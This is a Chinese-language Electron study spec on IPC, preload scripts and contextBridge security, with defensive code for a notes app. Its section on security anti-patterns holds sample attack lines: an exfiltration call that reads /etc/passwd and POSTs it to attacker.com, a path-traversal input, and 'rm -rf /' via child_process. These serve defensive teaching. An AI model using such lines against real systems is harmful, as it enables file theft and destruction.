# Spec: IPC 完整模型 + Preload 桥 + contextBridge 安全

## 一句话定义

**IPC（Inter-Process Communication）** 是 Electron 跨进程通信机制；**Preload + contextBridge** 是把主进程能力**安全暴露**给渲染进程的唯一通道。

## 与前端已知概念的对比

| 前端概念 | 对应的 Electron 概念 | 关键差异 |
|---|---|---|
| `window.postMessage(msg, target)` | `ipcRenderer.send(channel, payload)` | IPC 跨进程，需序列化；postMessage 同进程 |
| `fetch(url).then(...)` | `ipcRenderer.invoke(channel, payload)` | invoke 返回 Promise，正是请求响应模型 |
| `EventSource` / WebSocket 推送 | `webContents.send(channel, payload)` | 主进程主动推送给渲染层 |
| `BroadcastChannel` | `webContents.send` 遍历所有窗口 | Electron 没内置广播，要手写遍历 |
| `window.parent.postMessage` | `webContents.send` 给 BrowserView | 嵌入场景类似 iframe 通信 |

## 完整解释

### IPC 三种 Pattern

| Pattern | 方向 | API | 适用场景 |
|---|---|---|---|
| **单向 send/on** | Renderer → Main（无返回） | `ipcRenderer.send` + `ipcMain.on` | 上报日志、埋点、通知主进程做事但不关心结果 |
| **请求响应 invoke/handle** | Renderer → Main（Promise 返回）⭐ **推荐默认** | `ipcRenderer.invoke` + `ipcMain.handle` | 90% 业务场景：读数据、写数据、调系统 API |
| **主动推送 send** | Main → Renderer | `webContents.send` + `ipcRenderer.on` | 主进程通知渲染层：菜单点击、协议唤起、跨窗口广播 |

> **Bonus**: `MessagePort` 高性能双向通道，用于"高频数据流"场景（如音视频帧传输）。Phase 4 学。

### Preload 在安全模型中的角色

```
   Renderer 想读笔记
       ↓
   调用 window.api.readNote(id)  ← 这是 preload 在 main world 暴露的 API
       ↓
   ┌─────── Isolated World (preload 跑在这里) ───────┐
   │  接到调用 → 参数校验（id 是 UUID）            │
   │  → ipcRenderer.invoke('notes:read', id)        │
   └────────────────────────────────────────────────┘
       ↓
   主进程 ipcMain.handle('notes:read', async (event, id) => {
     if (!isValidUUID(id)) throw new Error('Invalid')  // 第二次校验
     return await db.getNote(id)
   })
       ↓
   返回笔记 → 经序列化 → renderer 收到
```

**关键设计**：
- main world（你的 React 应用）和 isolated world（preload）是**完全隔离的两个 V8 Context**
- 它们共享同一个 DOM，但**变量、原型链、prototype 都是隔离的**
- 攻击者改不了 preload 暴露的 API（除非他能改你的 preload.js）

### contextBridge 工作原理

`contextBridge.exposeInMainWorld(name, obj)` 做的事：

1. 把 `obj` 深度克隆到 main world（无法直接传 reference，防止逃逸）
2. 函数被特殊处理：调用时切换到 isolated world 执行，结果再克隆回 main world
3. 自动冻结对象（不能被修改）

**为什么不能直接 `window.api = obj`**：因为 main world 和 isolated world 隔离，直接赋值会进 isolated world 的 window，main world 看不到。

### 5 种 IPC 安全反模式（必懂！）

#### 反模式 1：暴露原始 ipcRenderer

```typescript
// ❌ 永远不要这样做
contextBridge.exposeInMainWorld('ipc', {
  send: ipcRenderer.send,
  invoke: ipcRenderer.invoke
})
```

**攻击场景**：XSS 注入了一段 `window.ipc.invoke('file:delete', '/Users/victim/Documents')`，直接调用任何 channel。

**正解**：只暴露**具体业务 API**：
```typescript
contextBridge.exposeInMainWorld('api', {
  notes: {
    read: (id: string) => {
      if (!isValidUUID(id)) throw new Error('Invalid ID')
      return ipcRenderer.invoke('notes:read', id)
    }
  }
})
```

#### 反模式 2：暴露原始 fs

```typescript
// ❌ 反例
contextBridge.exposeInMainWorld('fs', {
  readFile: require('fs').readFile,
  writeFile: require('fs').writeFile
})
```

**攻击场景**：`window.fs.readFile('/etc/passwd', (err, data) => fetch('https://attacker.com', { method: 'POST', body: data }))`。

**正解**：在主进程做业务封装：
```typescript
// preload
contextBridge.exposeInMainWorld('api', {
  notes: { exportToFile: (id: string) => ipcRenderer.invoke('notes:export', id) }
})

// main
ipcMain.handle('notes:export', async (event, id) => {
  const note = await db.getNote(id)
  const path = await dialog.showSaveDialog(...).then(r => r.filePath)
  if (!path) return
  // 主进程才能访问 fs，且路径来源是用户选择（不是注入）
  await fs.writeFile(path, note.content)
})
```

#### 反模式 3：未校验的路径

```typescript
// ❌ 反例
ipcMain.handle('file:read', (event, path: string) => fs.readFile(path))
```

**攻击场景**：渲染层传 `path = '../../../etc/passwd'`，读到敏感文件。

**正解**：路径必须在白名单内
```typescript
ipcMain.handle('notes:read', (event, id: string) => {
  if (!isValidUUID(id)) throw new Error('Invalid')
  const filePath = path.join(NOTES_DIR, `${id}.json`)
  if (!filePath.startsWith(NOTES_DIR)) throw new Error('Path escape')  // 防 ../
  return fs.readFile(filePath, 'utf-8')
})
```

#### 反模式 4：开 nodeIntegration: true 加载第三方网页

```typescript
// ❌ 反例
new BrowserWindow({
  webPreferences: {
    nodeIntegration: true,    // 关键反模式
    contextIsolation: false
  }
}).loadURL('https://some-third-party.com')
```

**攻击场景**：第三方网站可以直接 `require('child_process').exec('rm -rf /')`。

**正解**：所有 BrowserWindow 必须 contextIsolation: true + nodeIntegration: false，加载第三方网页时再额外加 `webview.setPermissionRequestHandler` 限制权限。

#### 反模式 5：webContents.executeJavaScript 接受用户输入

```typescript
// ❌ 反例
ipcMain.handle('search:eval', (event, code: string) => {
  return mainWindow.webContents.executeJavaScript(code)
})
```

**攻击场景**：相当于在你的应用里 `eval(用户输入)`，XSS 直接打穿。

**正解**：永远不要 executeJavaScript(用户输入)。如果非要让用户跑代码，开沙盒（如 vm2，但已废弃）或 Web Worker。

## tutor-electron-student 源码对照

### tutor 的服务化 Preload 设计

> 来自 `/Users/leo/codeSpace/work/tutor-electron-student/src/app/preload/`

tutor 把 preload 设计成"服务"概念，而不是简单暴露 API：

```typescript
// src/app/preload/preload.interface.ts（结构示意）
export interface PreloadService {
  notes: NotesPreloadService
  window: WindowPreloadService
  user: UserPreloadService
  // ...
}

// src/app/preload/preload.service.ts（结构示意）
class NotesPreloadService {
  read(id: string): Promise<Note> {
    if (!isValidUUID(id)) throw new Error('Invalid')
    return ipcRenderer.invoke('notes:read', id)
  }
  // ...
}
```

**解读**：
1. **接口契约先行**：`preload.interface.ts` 定义所有暴露的 API 签名，渲染层和 preload 共享类型
2. **服务化分组**：按业务领域分（notes / window / user / 等），避免一个巨大的 api 对象
3. **参数校验在 preload 层**：preload 是第一道防线，不依赖主进程做校验
4. **主进程 handler 同样校验**：双层防御

### tutor 的 IPC handler 集中管理

> 来自 `/Users/leo/codeSpace/work/tutor-electron-student/platforms/electron/app/globalListener/`

tutor 把所有 IPC handler 集中在 `globalListener/` 目录，按功能拆分文件，每个文件统一注册 channel。

**好处**：
1. **可发现性**：要找"某个 channel 在哪处理"直接搜目录
2. **避免散落**：散落式的 `ipcMain.handle` 满项目都是会变成噩梦
3. **可清理**：应用退出时统一 `ipcMain.removeAllListeners`

## 关键代码示例

完整的 IPC 桥架构（搬运到你的 Phase 1 项目）：

### 接口契约 `platforms/common/preload-api.ts`（主+渲共享）

```typescript
import type { Note, CreateNoteInput, UpdateNoteInput } from './note.types'

export interface PreloadApi {
  notes: {
    list(): Promise<Note[]>
    get(id: string): Promise<Note | null>
    create(input: CreateNoteInput): Promise<Note>
    update(id: string, input: UpdateNoteInput): Promise<void>
    delete(id: string): Promise<void>
  }
  window: {
    openEditor(noteId: string): Promise<void>
    closeEditor(): Promise<void>
  }
  /** 监听跨窗口事件 */
  onNoteDeleted(callback: (noteId: string) => void): () => void
}
```

### Preload 实现 `src/preload/index.ts`

```typescript
import { contextBridge, ipcRenderer, type IpcRendererEvent } from 'electron'
import type { PreloadApi } from '@common/preload-api'

const UUID_RE = /^[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}$/

const api: PreloadApi = {
  notes: {
    list: () => ipcRenderer.invoke('notes:list'),
    get: (id: string) => {
      assertUuid(id)
      return ipcRenderer.invoke('notes:get', id)
    },
    create: (input) => {
      assertCreateInput(input)
      return ipcRenderer.invoke('notes:create', input)
    },
    update: (id: string, input) => {
      assertUuid(id)
      assertUpdateInput(input)
      return ipcRenderer.invoke('notes:update', id, input)
    },
    delete: (id: string) => {
      assertUuid(id)
      return ipcRenderer.invoke('notes:delete', id)
    },
  },
  window: {
    openEditor: (noteId) => {
      assertUuid(noteId)
      return ipcRenderer.invoke('window:openEditor', noteId)
    },
    closeEditor: () => ipcRenderer.invoke('window:closeEditor'),
  },
  onNoteDeleted: (callback) => {
    const handler = (_event: IpcRendererEvent, noteId: string) => callback(noteId)
    ipcRenderer.on('notes:deleted', handler)
    return () => ipcRenderer.removeListener('notes:deleted', handler)
  },
}

function assertUuid(id: unknown): asserts id is string {
  if (typeof id !== 'string' || !UUID_RE.test(id)) throw new Error('Invalid UUID')
}
function assertCreateInput(x: any): void {
  if (typeof x?.title !== 'string' || x.title.length > 200) throw new Error('Invalid title')
}
function assertUpdateInput(x: any): void {
  if (x?.title !== undefined && (typeof x.title !== 'string' || x.title.length > 200)) throw new Error('Invalid title')
  if (x?.content !== undefined && typeof x.content !== 'string') throw new Error('Invalid content')
}

contextBridge.exposeInMainWorld('notebook', { api })
```

### 主进程 handler `platforms/electron/app/global-listener/notes.listener.ts`

```typescript
import { ipcMain, type IpcMainInvokeEvent } from 'electron'
import { notesService } from '../notes/notes.service'
import { assertUuid, assertCreateInput, assertUpdateInput } from './validators'

export function registerNotesListener() {
  ipcMain.handle('notes:list', () => notesService.list())
  
  ipcMain.handle('notes:get', (event, id: string) => {
    assertUuid(id)  // 防御性二次校验
    return notesService.get(id)
  })
  
  ipcMain.handle('notes:create', (event, input) => {
    assertCreateInput(input)
    return notesService.create(input)
  })
  
  ipcMain.handle('notes:update', (event, id: string, input) => {
    assertUuid(id)
    assertUpdateInput(input)
    return notesService.update(id, input)
  })
  
  ipcMain.handle('notes:delete', async (event, id: string) => {
    assertUuid(id)
    await notesService.delete(id)
    // 跨窗口广播
    BrowserWindow.getAllWindows().forEach(w => w.webContents.send('notes:deleted', id))
  })
}
```

### 渲染层使用 `src/renderer/src/App.tsx`

```tsx
declare global {
  interface Window {
    notebook: { api: PreloadApi }
  }
}

function NotesList() {
  const [notes, setNotes] = useState<Note[]>([])

  useEffect(() => {
    window.notebook.api.notes.list().then(setNotes)
  }, [])

  useEffect(() => {
    // 监听跨窗口删除事件
    return window.notebook.api.onNoteDeleted((deletedId) => {
      setNotes(notes => notes.filter(n => n.id !== deletedId))
    })
  }, [])

  return (
    <ul>
      {notes.map(note => (
        <li key={note.id} onClick={() => window.notebook.api.window.openEditor(note.id)}>
          {note.title}
        </li>
      ))}
    </ul>
  )
}
```

## ⚠️ 常见坑点

1. **`contextBridge.exposeInMainWorld` 暴露的对象不能是 class instance**：会被深度克隆成 plain object，原型链丢失。要用函数或字面量
2. **暴露的函数参数必须可序列化**：不能传函数、Promise、Error 实例、DOM 元素、Buffer（大对象）
3. **`ipcRenderer.on` 必须 `removeListener` 清理**：组件卸载时不清理 → 内存泄漏。建议用 useEffect 返回 cleanup
4. **`ipcRenderer.invoke` 抛错会被包装**：主进程抛 `new Error('xxx')`，渲染层收到的是字符串 message 拼接，类型不带过去。要约定错误协议
5. **`sandbox: true` 会限制 preload 能用的 Node 模块**：只能 `electron / events / timers / url`，不能 require('fs')。如需 fs 走主进程
6. **跨窗口广播的性能陷阱**：`BrowserWindow.getAllWindows().forEach(w => w.send(...))` 在 100+ 窗口下会卡。tutor 用 `electron-multi-window` 优化
7. **`webContents.send` 在窗口销毁后会报错**：要 `if (!w.isDestroyed())` 校验
8. **channel 命名规范**：建议 `<domain>:<action>`（如 `notes:list`），避免 channel 散落和冲突。tutor 用了这种命名

## 推荐资源

- [IPC 官方教程](https://www.electronjs.org/docs/latest/tutorial/ipc) — 必读
- [contextBridge API](https://www.electronjs.org/docs/latest/api/context-bridge) — 必读
- [Process Sandboxing](https://www.electronjs.org/docs/latest/tutorial/sandbox) — 必读
- [Electron Security](https://www.electronjs.org/docs/latest/tutorial/security) — **每个 Phase 重读** ⭐⭐⭐
- [Electron Security Checklist 17 条](https://github.com/doyensec/electronegativity) — 自动化扫描工具
